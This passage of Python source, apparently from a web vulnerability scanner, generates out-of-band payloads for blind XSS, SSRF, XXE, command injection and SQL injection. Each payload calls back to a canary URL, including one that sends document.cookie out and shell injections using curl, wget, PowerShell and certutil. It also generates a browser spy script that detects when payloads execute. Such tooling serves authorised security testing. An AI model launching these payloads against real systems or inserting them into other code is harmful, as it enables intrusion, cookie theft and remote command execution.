        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xss")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XSS,
            payload=f'" onfocus="fetch(\'{canary}?c=\'+document.cookie)" autofocus x="',
            canary_url=canary,
            description="Attribute context - event handler injection",
            context="attribute",
            encoding="none"
        ))
        
        # JSON context payload
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xss")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XSS,
            payload=f'{{"x":"</script><script>fetch(\'{canary}\')</script>"}}',
            canary_url=canary,
            description="JSON context - script tag breakout",
            context="json",
            encoding="none"
        ))
        
        if include_polyglots:
            # Polyglot that works in multiple contexts (URL context)
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "xss")
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_XSS,
                payload=f"javascript:fetch('{canary}?x=1')//",
                canary_url=canary,
                description="JavaScript protocol polyglot",
                context="url",
                encoding="url"
            ))
            
            # Event handler polyglot (script context)
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "xss")
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_XSS,
                payload=f"'-fetch('{canary}')-'",
                canary_url=canary,
                description="Event handler context polyglot",
                context="script",
                encoding="none"
            ))
            
            # Base64 encoded payload (for filters)
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "xss")
            import base64
            b64_payload = base64.b64encode(f"fetch('{canary}')".encode()).decode()
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_XSS,
                payload=f'<script>eval(atob("{b64_payload}"))</script>',
                canary_url=canary,
                description="Base64 encoded payload - bypasses keyword filters",
                context="html",
                encoding="base64"
            ))
        
        return payloads
    
    # =========================================================================
    # Blind SSRF Payloads
    # =========================================================================
    
    def generate_blind_ssrf_payloads(
        self,
        finding_id: Optional[str] = None
    ) -> List[BlindPayload]:
        """
        Generate blind SSRF payloads that trigger server-side requests.
        
        These payloads cause the vulnerable server to make requests to the
        canary URL, proving SSRF exploitation.
        
        Args:
            finding_id: Optional finding ID to include in callback
            
        Returns:
            List of BlindPayload objects
        """
        payloads: List[BlindPayload] = []
        
        # Direct URL
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "ssrf")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_SSRF,
            payload=canary,
            canary_url=canary,
            description="Direct URL SSRF",
            context="url"
        ))
        
        # Protocol-relative URL
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "ssrf")
        host = canary.split("://", 1)[-1]
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_SSRF,
            payload=f"//{host}",
            canary_url=canary,
            description="Protocol-relative SSRF",
            context="url"
        ))
        
        # URL with @ bypass (user:pass@host confusion)
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "ssrf")
        host = canary.split("://", 1)[-1]
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_SSRF,
            payload=f"http://localhost@{host}",
            canary_url=canary,
            description="URL @ bypass SSRF",
            context="url"
        ))
        
        # URL with # fragment bypass
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "ssrf")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_SSRF,
            payload=f"{canary}#",
            canary_url=canary,
            description="URL fragment bypass SSRF",
            context="url"
        ))
        
        # DNS rebinding preparation
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "ssrf")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_SSRF,
            payload=canary.replace("http://", "http://127.0.0.1."),
            canary_url=canary,
            description="DNS rebinding SSRF",
            context="url"
        ))
        
        return payloads
    
    # =========================================================================
    # Blind XXE Payloads
    # =========================================================================
    
    def generate_blind_xxe_payloads(
        self,
        finding_id: Optional[str] = None
    ) -> List[BlindPayload]:
        """
        Generate blind XXE payloads that trigger external entity resolution.
        
        These payloads cause the XML parser to fetch external resources,
        proving XXE exploitation.
        
        Args:
            finding_id: Optional finding ID to include in callback
            
        Returns:
            List of BlindPayload objects
        """
        payloads: List[BlindPayload] = []
        
        # Basic external entity
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xxe")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XXE,
            payload=f'''<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "{canary}">
]>
<data>&xxe;</data>''',
            canary_url=canary,
            description="Basic external entity XXE",
            context="xml"
        ))
        
        # Parameter entity (for blind exfiltration)
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xxe")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XXE,
            payload=f'''<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "{canary}/evil.dtd">
  %xxe;
]>
<data>test</data>''',
            canary_url=canary,
            description="Parameter entity XXE with external DTD",
            context="xml"
        ))
        
        # SVG XXE
        pid = self._generate_payload_id()
        canary = self._create_canary_url(pid, "xxe")
        payloads.append(BlindPayload(
            payload_id=pid,
            payload_type=BlindPayloadType.BLIND_XXE,
            payload=f'''<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "{canary}">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>''',
            canary_url=canary,
            description="SVG-based XXE",
            context="xml"
        ))
        
        return payloads
    
    # =========================================================================
    # Blind RCE Payloads
    # =========================================================================
    
    def generate_blind_rce_payloads(
        self,
        finding_id: Optional[str] = None,
        os_type: str = "linux"
    ) -> List[BlindPayload]:
        """
        Generate blind RCE payloads that trigger outbound requests.
        
        These payloads execute commands that make network requests to the
        canary URL, proving command execution.
        
        Args:
            finding_id: Optional finding ID to include in callback
            os_type: Target OS ("linux" or "windows")
            
        Returns:
            List of BlindPayload objects
        """
        payloads: List[BlindPayload] = []
        
        if os_type == "linux":
            # curl
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "rce")
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_RCE,
                payload=f'; curl {canary}',
                canary_url=canary,
                description="Linux curl blind RCE",
                context="shell"
            ))
            
            # wget
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "rce")
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_RCE,
                payload=f'; wget {canary}',
                canary_url=canary,
                description="Linux wget blind RCE",
                context="shell"
            ))
            
            # ping (DNS-based)
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "rce")
            host = canary.split("://", 1)[-1].split("/")[0]
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_RCE,
                payload=f'; ping -c 1 {host}',
                canary_url=canary,
                description="Linux ping blind RCE (DNS)",
                context="shell"
            ))
            
            # nslookup
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "rce")
            host = canary.split("://", 1)[-1].split("/")[0]
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_RCE,
                payload=f'; nslookup {host}',
                canary_url=canary,
                description="Linux nslookup blind RCE (DNS)",
                context="shell"
            ))
            
        else:  # Windows
            # PowerShell
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "rce")
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_RCE,
                payload=f'& powershell -c "Invoke-WebRequest -Uri {canary}"',
                canary_url=canary,
                description="Windows PowerShell blind RCE",
                context="shell"
            ))
            
            # certutil (often whitelisted)
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "rce")
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_RCE,
                payload=f'& certutil -urlcache -f {canary} NUL',
                canary_url=canary,
                description="Windows certutil blind RCE",
                context="shell"
            ))
            
            # nslookup
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "rce")
            host = canary.split("://", 1)[-1].split("/")[0]
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_RCE,
                payload=f'& nslookup {host}',
                canary_url=canary,
                description="Windows nslookup blind RCE (DNS)",
                context="shell"
            ))
        
        return payloads
    
    # =========================================================================
    # Blind SQLi Payloads (OOB)
    # =========================================================================
    
    def generate_blind_sqli_payloads(
        self,
        finding_id: Optional[str] = None,
        db_type: str = "mysql"
    ) -> List[BlindPayload]:
        """
        Generate blind SQL injection payloads with OOB exfiltration.
        
        These payloads cause the database to make external requests,
        proving SQL injection and enabling data exfiltration.
        
        Args:
            finding_id: Optional finding ID to include in callback
            db_type: Database type (mysql, mssql, oracle, postgres)
            
        Returns:
            List of BlindPayload objects
        """
        payloads: List[BlindPayload] = []
        
        if db_type == "mysql":
            # LOAD_FILE with UNC (Windows MySQL)
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "sqli")
            host = canary.split("://", 1)[-1].split("/")[0]
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_SQLI,
                payload=f"' UNION SELECT LOAD_FILE('\\\\\\\\{host}\\\\a')-- -",
                canary_url=canary,
                description="MySQL LOAD_FILE UNC path OOB",
                context="sql"
            ))
            
        elif db_type == "mssql":
            # xp_dirtree
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "sqli")
            host = canary.split("://", 1)[-1].split("/")[0]
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_SQLI,
                payload=f"'; EXEC master..xp_dirtree '\\\\{host}\\a'-- -",
                canary_url=canary,
                description="MSSQL xp_dirtree OOB",
                context="sql"
            ))
            
        elif db_type == "oracle":
            # UTL_HTTP
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "sqli")
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_SQLI,
                payload=f"' UNION SELECT UTL_HTTP.REQUEST('{canary}') FROM DUAL-- -",
                canary_url=canary,
                description="Oracle UTL_HTTP OOB",
                context="sql"
            ))
            
        elif db_type == "postgres":
            # COPY with program
            pid = self._generate_payload_id()
            canary = self._create_canary_url(pid, "sqli")
            payloads.append(BlindPayload(
                payload_id=pid,
                payload_type=BlindPayloadType.BLIND_SQLI,
                payload=f"'; COPY (SELECT '') TO PROGRAM 'curl {canary}'-- -",
                canary_url=canary,
                description="PostgreSQL COPY TO PROGRAM OOB",
                context="sql"
            ))
        
        return payloads
    
    # =========================================================================
    # Generate All Payloads
    # =========================================================================
    
    def generate_all_payloads(
        self,
        finding_id: Optional[str] = None
    ) -> Dict[str, List[BlindPayload]]:
        """
        Generate all types of blind payloads.
        
        Returns:
            Dictionary mapping payload type to list of payloads
        """
        return {
            "blind_xss": self.generate_blind_xss_payloads(finding_id),
            "blind_ssrf": self.generate_blind_ssrf_payloads(finding_id),
            "blind_xxe": self.generate_blind_xxe_payloads(finding_id),
            "blind_rce_linux": self.generate_blind_rce_payloads(finding_id, "linux"),
            "blind_rce_windows": self.generate_blind_rce_payloads(finding_id, "windows"),
            "blind_sqli_mysql": self.generate_blind_sqli_payloads(finding_id, "mysql"),
            "blind_sqli_mssql": self.generate_blind_sqli_payloads(finding_id, "mssql"),
        }
    
    def save_payloads_to_file(
        self,
        payloads: List[BlindPayload],
        filename: str = "blind_payloads.txt"
    ) -> Optional[Path]:
        """
        Save generated payloads to a file.
        
        Args:
            payloads: List of BlindPayload objects
            filename: Output filename
            
        Returns:
            Path to saved file, or None if no output_dir
        """
        if not self.output_dir:
            logger.warning("No output directory configured")
            return None
        
        self.output_dir.mkdir(parents=True, exist_ok=True)
        file_path = self.output_dir / filename
        
        with open(file_path, 'w', encoding='utf-8') as f:
            f.write("# Blind Payloads for OOB Detection\n")
            f.write(f"# Generated: {datetime.now().isoformat()}\n")
            f.write(f"# Canary Base URL: {self.canary_base_url}\n\n")
            
            for payload in payloads:
                f.write(f"# {payload.description}\n")
                f.write(f"# Type: {payload.payload_type.value}\n")
                f.write(f"# Canary: {payload.canary_url}\n")
                f.write(f"{payload.payload}\n\n")
        
        logger.info(f"Saved {len(payloads)} payloads to {file_path}")
        return file_path


class PlaywrightSpyGenerator:
    """
    Generates JavaScript spy scripts for Playwright-based active verification.
    
    The spy script hooks into dangerous sinks and detects when canary payloads
    are executed, providing proof of exploitability.
    """
    
    # Default canary tokens
    DEFAULT_CANARY = "jsanalyzer_payload"
    XSS_CANARY = "jsanalyzer_xss_canary"
    
    def __init__(self, canary: str = None):
        """
        Initialize the Playwright Spy Generator.
        
        Args:
            canary: Custom canary token to detect in payloads
        """
        self.canary = canary or self.DEFAULT_CANARY
    
    def generate_spy_script(self) -> str:
        """
        Generate a comprehensive spy script for Playwright injection.
        
        This script hooks into:
        - alert/prompt/confirm dialogs
        - eval/Function constructors
        - document.write/writeln
        - innerHTML/outerHTML setters
        - DOM insertion methods
        - fetch/XMLHttpRequest (for SSRF detection)
        - location changes (for open redirect)
        
        Returns:
            JavaScript code to inject via page.add_init_script()
        """
        return f'''
(function() {{
    'use strict';
    
    // Canary token for detection
    const CANARY = "{self.canary}";
    const XSS_CANARY = "{self.XSS_CANARY}";
    
    // Detection log - accessible via window.__JSA_DETECTIONS__
    window.__JSA_DETECTIONS__ = [];
    window.__JSA_TRIGGERED__ = false;
    
    // Helper: Log vulnerability detection
    function logVulnerability(type, sink, payload, stack) {{
        const detection = {{
            type: type,
            sink: sink,
            payload: String(payload).substring(0, 500),
            timestamp: new Date().toISOString(),
            url: window.location.href,
            stack: stack || new Error().stack
        }};
        
        window.__JSA_DETECTIONS__.push(detection);
        window.__JSA_TRIGGERED__ = true;
        
        // Log to console for Playwright to capture
        console.log('[JSA_VULNERABILITY_TRIGGERED]', JSON.stringify(detection));
    }}
    
    // Helper: Check if value contains canary
    function containsCanary(value) {{
        if (!value) return false;
        const str = String(value);
        return str.includes(CANARY) || str.includes(XSS_CANARY);
    }}
    
    // ==================== DIALOG HOOKS ====================
    
    // Hook alert
    const originalAlert = window.alert;
    window.alert = function(msg) {{
        if (containsCanary(msg)) {{
            logVulnerability('XSS', 'alert()', msg);
        }}
        // Don't actually show the alert to avoid blocking
        console.log('[JSA_ALERT_INTERCEPTED]', msg);
    }};
    
    // Hook confirm
    const originalConfirm = window.confirm;
    window.confirm = function(msg) {{
        if (containsCanary(msg)) {{
            logVulnerability('XSS', 'confirm()', msg);
        }}
        console.log('[JSA_CONFIRM_INTERCEPTED]', msg);
        return false;
    }};
    
    // Hook prompt
    const originalPrompt = window.prompt;
    window.prompt = function(msg, defaultValue) {{
        if (containsCanary(msg) || containsCanary(defaultValue)) {{
            logVulnerability('XSS', 'prompt()', msg);
        }}
        console.log('[JSA_PROMPT_INTERCEPTED]', msg);
        return null;
    }};
    
    // ==================== EVAL HOOKS ====================
    
    // Hook eval
    const originalEval = window.eval;
    window.eval = function(code) {{
        if (containsCanary(code)) {{
            logVulnerability('CODE_EXECUTION', 'eval()', code);
        }}
        return originalEval.call(this, code);
    }};
    
    // Hook Function constructor
    const OriginalFunction = window.Function;
    window.Function = function(...args) {{
        const code = args.join(' ');
        if (containsCanary(code)) {{
            logVulnerability('CODE_EXECUTION', 'Function()', code);
        }}
        return new OriginalFunction(...args);
    }};
    window.Function.prototype = OriginalFunction.prototype;
    
    // ==================== TIMER HOOKS ====================
    
    // Hook setTimeout
    const originalSetTimeout = window.setTimeout;
    window.setTimeout = function(handler, timeout, ...args) {{
        if (typeof handler === 'string' && containsCanary(handler)) {{
            logVulnerability('CODE_EXECUTION', 'setTimeout()', handler);
        }}
        return originalSetTimeout.call(this, handler, timeout, ...args);
    }};
    
    // Hook setInterval
    const originalSetInterval = window.setInterval;
    window.setInterval = function(handler, timeout, ...args) {{
        if (typeof handler === 'string' && containsCanary(handler)) {{
            logVulnerability('CODE_EXECUTION', 'setInterval()', handler);
        }}
        return originalSetInterval.call(this, handler, timeout, ...args);
    }};
    
    // ==================== DOM MANIPULATION HOOKS ====================
    
    // Hook document.write
    const originalWrite = document.write;
    document.write = function(content) {{
        if (containsCanary(content)) {{
            logVulnerability('DOM_XSS', 'document.write()', content);
        }}
        return originalWrite.call(this, content);
    }};
    
    // Hook document.writeln
    const originalWriteln = document.writeln;
    document.writeln = function(content) {{
        if (containsCanary(content)) {{
            logVulnerability('DOM_XSS', 'document.writeln()', content);
        }}
        return originalWriteln.call(this, content);
    }};
    
    // Hook innerHTML setter
    const originalInnerHTMLDescriptor = Object.getOwnPropertyDescriptor(Element.prototype, 'innerHTML');
    Object.defineProperty(Element.prototype, 'innerHTML', {{
        set: function(value) {{
            if (containsCanary(value)) {{
                logVulnerability('DOM_XSS', 'innerHTML', value);
            }}
            return originalInnerHTMLDescriptor.set.call(this, value);
        }},
        get: originalInnerHTMLDescriptor.get,
        configurable: true
    }});
    
    // Hook outerHTML setter
    const originalOuterHTMLDescriptor = Object.getOwnPropertyDescriptor(Element.prototype, 'outerHTML');
    if (originalOuterHTMLDescriptor) {{
        Object.defineProperty(Element.prototype, 'outerHTML', {{
            set: function(value) {{
                if (containsCanary(value)) {{
                    logVulnerability('DOM_XSS', 'outerHTML', value);
                }}
                return originalOuterHTMLDescriptor.set.call(this, value);
            }},
            get: originalOuterHTMLDescriptor.get,
            configurable: true
        }});
    }}
    
    // Hook insertAdjacentHTML
    const originalInsertAdjacentHTML = Element.prototype.insertAdjacentHTML;
    Element.prototype.insertAdjacentHTML = function(position, html) {{
        if (containsCanary(html)) {{
            logVulnerability('DOM_XSS', 'insertAdjacentHTML()', html);
        }}
        return originalInsertAdjacentHTML.call(this, position, html);
    }};
    
    // ==================== LOCATION HOOKS (Open Redirect) ====================
    
    // Hook location.href setter
    const locationHrefDescriptor = Object.getOwnPropertyDescriptor(window, 'location');
    if (locationHrefDescriptor && locationHrefDescriptor.configurable) {{
        // Note: location is usually not configurable, use MutationObserver instead
    }}
    
    // Hook window.location.assign
    const originalAssign = window.location.assign;
    if (originalAssign) {{
        window.location.assign = function(url) {{
            if (containsCanary(url)) {{
                logVulnerability('OPEN_REDIRECT', 'location.assign()', url);
            }}
            return originalAssign.call(this, url);
        }};
    }}
    
    // Hook window.location.replace
    const originalReplace = window.location.replace;
    if (originalReplace) {{
        window.location.replace = function(url) {{
            if (containsCanary(url)) {{
                logVulnerability('OPEN_REDIRECT', 'location.replace()', url);
            }}
            return originalReplace.call(this, url);
        }};
    }}
    
    // ==================== NETWORK HOOKS (SSRF Detection) ====================
    
    // Hook fetch
    const originalFetch = window.fetch;
    window.fetch = function(input, init) {{
        const url = typeof input === 'string' ? input : input.url;
        if (containsCanary(url)) {{
            logVulnerability('SSRF', 'fetch()', url);
        }}
        return originalFetch.call(this, input, init);
    }};
    
    // Hook XMLHttpRequest.open
    const originalXHROpen = XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open = function(method, url, ...args) {{
        if (containsCanary(url)) {{
            logVulnerability('SSRF', 'XMLHttpRequest.open()', url);
        }}
        return originalXHROpen.call(this, method, url, ...args);
    }};
    
    // ==================== SCRIPT INJECTION DETECTION ====================
    
    // Monitor for script creation with canary in src
    const originalCreateElement = document.createElement;
    document.createElement = function(tagName) {{
        const element = originalCreateElement.call(this, tagName);
        
        if (tagName.toLowerCase() === 'script') {{
            // Hook src attribute
            const srcDescriptor = Object.getOwnPropertyDescriptor(HTMLScriptElement.prototype, 'src');
            if (srcDescriptor) {{
                Object.defineProperty(element, 'src', {{
                    set: function(value) {{
                        if (containsCanary(value)) {{
                            logVulnerability('SCRIPT_INJECTION', 'script.src', value);
                        }}
                        return srcDescriptor.set.call(this, value);
                    }},
                    get: srcDescriptor.get,
                    configurable: true
                }});
            }}
        }}
        
        return element;
    }};
    
    // ==================== POSTMESSAGE HOOKS ====================
    
    // Hook postMessage
    const originalPostMessage = window.postMessage;
    window.postMessage = function(message, targetOrigin, transfer) {{
        if (containsCanary(JSON.stringify(message))) {{
            logVulnerability('POSTMESSAGE', 'postMessage()', JSON.stringify(message));
        }}
        return originalPostMessage.call(this, message, targetOrigin, transfer);
    }};
    
    // ==================== STORAGE HOOKS ====================
    
    // Hook localStorage.setItem
    const originalLocalStorageSetItem = Storage.prototype.setItem;
    Storage.prototype.setItem = function(key, value) {{
        if (containsCanary(key) || containsCanary(value)) {{
            logVulnerability('STORAGE_XSS', 'localStorage.setItem()', key + '=' + value);
        }}
        return originalLocalStorageSetItem.call(this, key, value);
    }};
    
    console.log('[JSA_SPY_SCRIPT_LOADED] Canary:', CANARY);
}})();
'''
    
    def generate_dialog_detection_script(self) -> str:
        """
        Generate a lightweight script focused only on dialog detection.
        
        Returns:
            JavaScript code for dialog-only detection
        """
        return f'''
(function() {{
    'use strict';
    
    const CANARY = "{self.canary}";
    window.__JSA_DIALOG_TRIGGERED__ = false;
    window.__JSA_DIALOG_MESSAGE__ = null;
    
    // Intercept alert
    const originalAlert = window.alert;
    window.alert = function(msg) {{
        if (String(msg).includes(CANARY)) {{
            window.__JSA_DIALOG_TRIGGERED__ = true;
            window.__JSA_DIALOG_MESSAGE__ = msg;
            console.log('[JSA_XSS_CONFIRMED]', msg);
        }}
    }};
    
    // Intercept prompt
    const originalPrompt = window.prompt;
    window.prompt = function(msg) {{
        if (String(msg).includes(CANARY)) {{
            window.__JSA_DIALOG_TRIGGERED__ = true;
            window.__JSA_DIALOG_MESSAGE__ = msg;
            console.log('[JSA_XSS_CONFIRMED]', msg);
        }}
        return null;
    }};
    
    // Intercept confirm
    const originalConfirm = window.confirm;
    window.confirm = function(msg) {{
        if (String(msg).includes(CANARY)) {{
            window.__JSA_DIALOG_TRIGGERED__ = true;
            window.__JSA_DIALOG_MESSAGE__ = msg;
            console.log('[JSA_XSS_CONFIRMED]', msg);
        }}
        return false;
    }};
}})();
'''
    
    def get_canary_payload_xss(self) -> str:
        """Get an XSS payload that uses the canary for detection."""
        return f'<img src=x onerror="alert(\'{self.canary}\')">'
    
    def get_canary_payload_script(self) -> str:
        """Get a script-based canary payload."""
        return f'<script>alert("{self.canary}")</script>'
    
    def get_canary_payload_svg(self) -> str:
        """Get an SVG-based canary payload."""
        return f'<svg onload="alert(\'{self.canary}\')">'
    
    def get_all_xss_payloads(self) -> List[str]:
        """Get all XSS payloads with the canary."""
        return [
            f'<img src=x onerror="alert(\'{self.canary}\')">',
            f'<svg onload="alert(\'{self.canary}\')">',
            f'<script>alert("{self.canary}")</script>',
            f'"><script>alert("{self.canary}")</script>',
            f"'-alert('{self.canary}')-'",
            f'<body onload="alert(\'{self.canary}\')">',
            f'<input onfocus="alert(\'{self.canary}\')" autofocus>',
            f'<marquee onstart="alert(\'{self.canary}\')">',
            f'<video><source onerror="alert(\'{self.canary}\')">',
            f'javascript:alert("{self.canary}")',
        ]

